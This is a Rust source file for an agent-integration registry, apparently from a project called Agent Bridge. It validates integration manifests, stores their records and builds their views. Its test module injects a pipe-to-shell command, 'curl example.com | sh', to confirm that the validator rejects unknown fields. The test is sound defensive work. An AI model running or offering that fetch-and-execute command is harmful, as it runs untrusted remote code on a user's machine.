use std::collections::HashMap;

use bridge_core::model::now_ms;
use bridge_core::supervision::AgentEventType;
use bridge_storage::{Database, IntegrationRecord};
use parking_lot::RwLock;
use serde::{Deserialize, Serialize};

use super::Scope;
use super::adapters::{self, BUILT_IN, Stability};
use crate::error::ApiError;

pub const MANIFEST_VERSION: u32 = 1;
const MAX_ID: usize = 63;
const MAX_NAME: usize = 80;
const MAX_DESCRIPTION: usize = 300;
const MAX_VERSION: usize = 32;
const MAX_EXTERNAL: usize = 50;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Kind {
    BuiltinAdapter,
    External,
    ProfilePackage,
}

impl Kind {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::BuiltinAdapter => "builtin_adapter",
            Self::External => "external",
            Self::ProfilePackage => "profile_package",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ManifestType {
    /// Reports what an agent is doing, for the runs of the profiles that use it.
    Adapter,
    /// Reads Agent Bridge through the integration API with a token.
    Integration,
}

/// What an external integration says about itself. It is a description, not
/// a program: it cannot name anything to run, install or download, and
/// registering it grants nothing.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Manifest {
    pub manifest_version: u32,
    pub id: String,
    pub name: String,
    pub version: String,
    #[serde(rename = "type")]
    pub kind: ManifestType,
    #[serde(default)]
    pub agent: Option<String>,
    pub protocol_version: String,
    #[serde(default)]
    pub description: Option<String>,
    pub permissions: Vec<Scope>,
    #[serde(default)]
    pub capabilities: Vec<AgentEventType>,
}

fn bad(message: impl Into<String>) -> ApiError {
    ApiError::bad_request("invalid_manifest", message)
}

fn text(what: &str, value: &str, max: usize) -> Result<(), ApiError> {
    if value.trim().is_empty() || value.chars().count() > max || value.chars().any(char::is_control)
    {
        return Err(bad(format!(
            "{what} must be 1 to {max} characters without control characters"
        )));
    }
    Ok(())
}

pub fn valid_id(id: &str) -> bool {
    let bytes = id.as_bytes();
    (2..=MAX_ID).contains(&bytes.len())
        && bytes[0].is_ascii_lowercase()
        && bytes
            .iter()
            .all(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit() || *byte == b'-')
        && !id.ends_with('-')
        && !id.contains("--")
}

fn valid_version(version: &str) -> bool {
    let core = version.split(['-', '+']).next().unwrap_or("");
    let parts: Vec<&str> = core.split('.').collect();
    version.len() <= MAX_VERSION
        && parts.len() == 3
        && parts
            .iter()
            .all(|part| !part.is_empty() && part.bytes().all(|byte| byte.is_ascii_digit()))
        && version
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'.' | b'-' | b'+'))
}

impl Manifest {
    pub fn validate(&self) -> Result<(), ApiError> {
        if self.manifest_version != MANIFEST_VERSION {
            return Err(bad(format!(
                "this Agent Bridge reads manifest version {MANIFEST_VERSION}"
            )));
        }
        if !valid_id(&self.id) {
            return Err(bad(
                "id must be 2 to 63 lowercase letters, digits and single hyphens, starting with a letter",
            ));
        }
        if adapters::built_in(&self.id).is_some() {
            return Err(bad("this id belongs to an adapter Agent Bridge ships"));
        }
        text("name", &self.name, MAX_NAME)?;
        if !valid_version(&self.version) {
            return Err(bad("version must look like 1.2.3"));
        }
        if self.protocol_version.split('.').next() != Some("1")
            || !self.protocol_version.starts_with("1.")
        {
            return Err(ApiError::bad_request(
                "incompatible_manifest",
                "this Agent Bridge speaks integration protocol 1.x",
            ));
        }
        if let Some(description) = &self.description {
            text("description", description, MAX_DESCRIPTION)?;
        }
        let mut permissions = self.permissions.clone();
        permissions.sort();
        permissions.dedup();
        if permissions.len() != self.permissions.len() {
            return Err(bad("permissions are listed more than once"));
        }
        match self.kind {
            ManifestType::Adapter => {
                let Some(agent) = &self.agent else {
                    return Err(bad("an adapter names the agent it reports for"));
                };
                text("agent", agent, MAX_NAME)?;
                if self.permissions != [Scope::AgentEventsWrite] {
                    return Err(bad(
                        "an adapter asks for agent-events:write and nothing else",
                    ));
                }
                if self.capabilities.is_empty() {
                    return Err(bad("an adapter lists the events it reports"));
                }
                let mut capabilities = self.capabilities.clone();
                capabilities.sort_by_key(|event| event.as_str());
                capabilities.dedup();
                if capabilities.len() != self.capabilities.len() {
                    return Err(bad("capabilities are listed more than once"));
                }
            }
            ManifestType::Integration => {
                if let Some(agent) = &self.agent {
                    text("agent", agent, MAX_NAME)?;
                }
                if self.permissions.is_empty()
                    || self.permissions.iter().any(|scope| !scope.grantable())
                {
                    return Err(bad("an integration asks for one or more read permissions"));
                }
                if !self.capabilities.is_empty() {
                    return Err(bad("only adapters list agent events"));
                }
            }
        }
        Ok(())
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Status {
    Available,
    Enabled,
    Disabled,
    Incompatible,
    Experimental,
    Error,
}

#[derive(Debug, Clone, Serialize)]
pub struct IntegrationView {
    pub id: String,
    pub name: String,
    pub version: String,
    pub description: String,
    #[serde(rename = "type")]
    pub kind: Kind,
    pub adapter: bool,
    pub agent: Option<String>,
    pub stability: Option<Stability>,
    pub status: Status,
    pub enabled: bool,
    pub protocol_version: String,
    pub tested_versions: Option<String>,
    pub tested_platforms: Option<String>,
    pub capabilities: Vec<AgentEventType>,
    pub observed_capabilities: Vec<AgentEventType>,
    pub requested_permissions: Vec<Scope>,
    pub granted_permissions: Vec<Scope>,
    pub registered_at: Option<i64>,
    pub updated_at: Option<i64>,
    pub last_error: Option<String>,
}

pub struct Registry {
    records: RwLock<HashMap<String, IntegrationRecord>>,
}

fn scopes(names: &[String]) -> Vec<Scope> {
    names.iter().filter_map(|name| Scope::parse(name)).collect()
}

impl Registry {
    pub async fn load(database: &Database) -> anyhow::Result<Self> {
        let records = database
            .list_integrations()
            .await?
            .into_iter()
            .map(|record| (record.id.clone(), record))
            .collect();
        Ok(Self {
            records: RwLock::new(records),
        })
    }

    pub fn record(&self, id: &str) -> Option<IntegrationRecord> {
        self.records.read().get(id).cloned()
    }

    pub fn enabled(&self, id: &str) -> bool {
        self.records
            .read()
            .get(id)
            .is_some_and(|record| record.enabled)
    }

    pub fn is_adapter(&self, id: &str) -> bool {
        adapters::built_in(id).is_some()
            || self.records.read().get(id).is_some_and(|record| {
                record.kind == Kind::External.as_str()
                    && manifest_of(record)
                        .is_some_and(|manifest| manifest.kind == ManifestType::Adapter)
            })
    }

    pub fn enabled_ids(&self) -> Vec<String> {
        self.records
            .read()
            .values()
            .filter(|record| record.enabled)
            .map(|record| record.id.clone())
            .collect()
    }

    pub async fn save(
        &self,
        database: &Database,
        record: IntegrationRecord,
    ) -> Result<(), ApiError> {
        database.save_integration(&record).await?;
        self.records.write().insert(record.id.clone(), record);
        Ok(())
    }

    pub async fn remove(&self, database: &Database, id: &str) -> Result<(), ApiError> {
        database.delete_integration(id).await?;
        self.records.write().remove(id);
        Ok(())
    }

    pub fn external_count(&self) -> usize {
        self.records
            .read()
            .values()
            .filter(|record| record.kind == Kind::External.as_str())
            .count()
    }

    pub fn can_register(&self) -> Result<(), ApiError> {
        if self.external_count() >= MAX_EXTERNAL {
            return Err(ApiError::conflict(
                "too_many_integrations",
                format!("at most {MAX_EXTERNAL} external integrations can be registered"),
            ));
        }
        Ok(())
    }

    pub fn list(&self) -> Vec<IntegrationView> {
        let records = self.records.read();
        let mut views: Vec<IntegrationView> = BUILT_IN
            .iter()
            .map(|adapter| {
                let record = records.get(adapter.id);
                let enabled = record.is_some_and(|record| record.enabled);
                let status = match record {
                    Some(record) if record.last_error.is_some() => Status::Error,
                    Some(record) if record.enabled => Status::Enabled,
                    _ if adapter.stability == Stability::Experimental => Status::Experimental,
                    Some(_) => Status::Disabled,
                    None => Status::Available,
                };
                IntegrationView {
                    id: adapter.id.to_owned(),
                    name: adapter.name.to_owned(),
                    version: env!("CARGO_PKG_VERSION").to_owned(),
                    description: adapter.description.to_owned(),
                    kind: Kind::BuiltinAdapter,
                    adapter: true,
                    agent: Some(adapter.agent.to_owned()),
                    stability: Some(adapter.stability),
                    status,
                    enabled,
                    protocol_version: super::ADAPTER_PROTOCOL_VERSION.to_owned(),
                    tested_versions: Some(adapter.tested_versions.to_owned()),
                    tested_platforms: Some(adapter.tested_platforms.to_owned()),
                    capabilities: adapter
                        .capabilities
                        .iter()
                        .map(|support| support.event)
                        .collect(),
                    observed_capabilities: adapter
                        .capabilities
                        .iter()
                        .filter(|support| support.observed)
                        .map(|support| support.event)
                        .collect(),
                    requested_permissions: vec![Scope::AgentEventsWrite],
                    granted_permissions: record
                        .map(|record| scopes(&record.granted_permissions))
                        .unwrap_or_default(),
                    registered_at: record.map(|record| record.registered_at),
                    updated_at: record.map(|record| record.updated_at),
                    last_error: record.and_then(|record| record.last_error.clone()),
                }
            })
            .collect();
        let mut others: Vec<&IntegrationRecord> = records
            .values()
            .filter(|record| adapters::built_in(&record.id).is_none())
            .collect();
        others.sort_by_key(|record| record.registered_at);
        for record in others {
            views.push(view_of(record));
        }
        views
    }

    pub fn view(&self, id: &str) -> Option<IntegrationView> {
        self.list().into_iter().find(|view| view.id == id)
    }
}

pub fn manifest_of(record: &IntegrationRecord) -> Option<Manifest> {
    record
        .manifest
        .clone()
        .and_then(|manifest| serde_json::from_value(manifest).ok())
}

fn view_of(record: &IntegrationRecord) -> IntegrationView {
    let manifest = manifest_of(record);
    let kind = if record.kind == Kind::ProfilePackage.as_str() {
        Kind::ProfilePackage
    } else {
        Kind::External
    };
    let compatible = kind == Kind::ProfilePackage
        || manifest
            .as_ref()
            .is_some_and(|manifest| manifest.validate().is_ok());
    let status = if !compatible {
        Status::Incompatible
    } else if record.last_error.is_some() {
        Status::Error
    } else if record.enabled {
        Status::Enabled
    } else {
        Status::Disabled
    };
    let name = manifest
        .as_ref()
        .map(|manifest| manifest.name.clone())
        .or_else(|| {
            record
                .manifest
                .as_ref()
                .and_then(|value| value.get("name"))
                .and_then(|name| name.as_str())
                .map(str::to_owned)
        })
        .unwrap_or_else(|| record.id.clone());
    IntegrationView {
        id: record.id.clone(),
        name,
        version: manifest
            .as_ref()
            .map_or_else(|| "1".to_owned(), |manifest| manifest.version.clone()),
        description: manifest
            .as_ref()
            .and_then(|manifest| manifest.description.clone())
            .unwrap_or_else(|| match kind {
                Kind::ProfilePackage => "An agent profile imported from a file".to_owned(),
                _ => String::new(),
            }),
        kind,
        adapter: manifest
            .as_ref()
            .is_some_and(|manifest| manifest.kind == ManifestType::Adapter),
        agent: manifest
            .as_ref()
            .and_then(|manifest| manifest.agent.clone()),
        stability: None,
        status,
        enabled: record.enabled,
        protocol_version: manifest
            .as_ref()
            .map_or_else(String::new, |manifest| manifest.protocol_version.clone()),
        tested_versions: None,
        tested_platforms: None,
        capabilities: manifest
            .as_ref()
            .map(|manifest| manifest.capabilities.clone())
            .unwrap_or_default(),
        observed_capabilities: Vec::new(),
        requested_permissions: manifest
            .as_ref()
            .map(|manifest| manifest.permissions.clone())
            .unwrap_or_default(),
        granted_permissions: scopes(&record.granted_permissions),
        registered_at: Some(record.registered_at),
        updated_at: Some(record.updated_at),
        last_error: record.last_error.clone(),
    }
}

pub fn new_record(id: &str, kind: Kind, manifest: Option<serde_json::Value>) -> IntegrationRecord {
    let now = now_ms();
    IntegrationRecord {
        id: id.to_owned(),
        kind: kind.as_str().to_owned(),
        manifest,
        enabled: false,
        granted_permissions: Vec::new(),
        generated_files: Vec::new(),
        registered_at: now,
        updated_at: now,
        last_error: None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn manifest() -> serde_json::Value {
        serde_json::json!({
            "manifest_version": 1,
            "id": "example-adapter",
            "name": "Example adapter",
            "version": "1.0.0",
            "type": "adapter",
            "agent": "Example agent",
            "protocol_version": "1.0",
            "permissions": ["agent-events:write"],
            "capabilities": ["turn_started", "turn_completed"]
        })
    }

    fn check(value: serde_json::Value) -> Result<(), String> {
        let manifest: Manifest =
            serde_json::from_value(value).map_err(|error| error.to_string())?;
        manifest.validate().map_err(|error| error.code().to_owned())
    }

    #[test]
    fn a_manifest_describes_and_cannot_ask_for_more() {
        assert_eq!(check(manifest()), Ok(()));
        let mut extra = manifest();
        extra["command"] = serde_json::json!("curl example.com | sh");
        assert!(check(extra).unwrap_err().contains("unknown field"));
        let mut trusted = manifest();
        trusted["trusted"] = serde_json::json!(true);
        assert!(check(trusted).is_err());
        let mut builtin = manifest();
        builtin["id"] = serde_json::json!("claude-code");
        assert_eq!(check(builtin), Err("invalid_manifest".to_owned()));
        let mut grab = manifest();
        grab["permissions"] = serde_json::json!(["agent-events:write", "events:read"]);
        assert_eq!(check(grab), Err("invalid_manifest".to_owned()));
        let mut future = manifest();
        future["protocol_version"] = serde_json::json!("2.0");
        assert_eq!(check(future), Err("incompatible_manifest".to_owned()));
        let mut unknown = manifest();
        unknown["capabilities"] = serde_json::json!(["mind_reading"]);
        assert!(check(unknown).is_err());
        let mut reader = manifest();
        reader["type"] = serde_json::json!("integration");
        reader["permissions"] = serde_json::json!(["agent-events:write"]);
        assert_eq!(check(reader), Err("invalid_manifest".to_owned()));
        for id in ["A", "-a", "a--b", "a-", "a_b", &"a".repeat(64)] {
            assert!(!valid_id(id), "{id}");
        }
        assert!(valid_version("1.2.3-beta.1") && !valid_version("1.2") && !valid_version("v1.2.3"));
    }
}
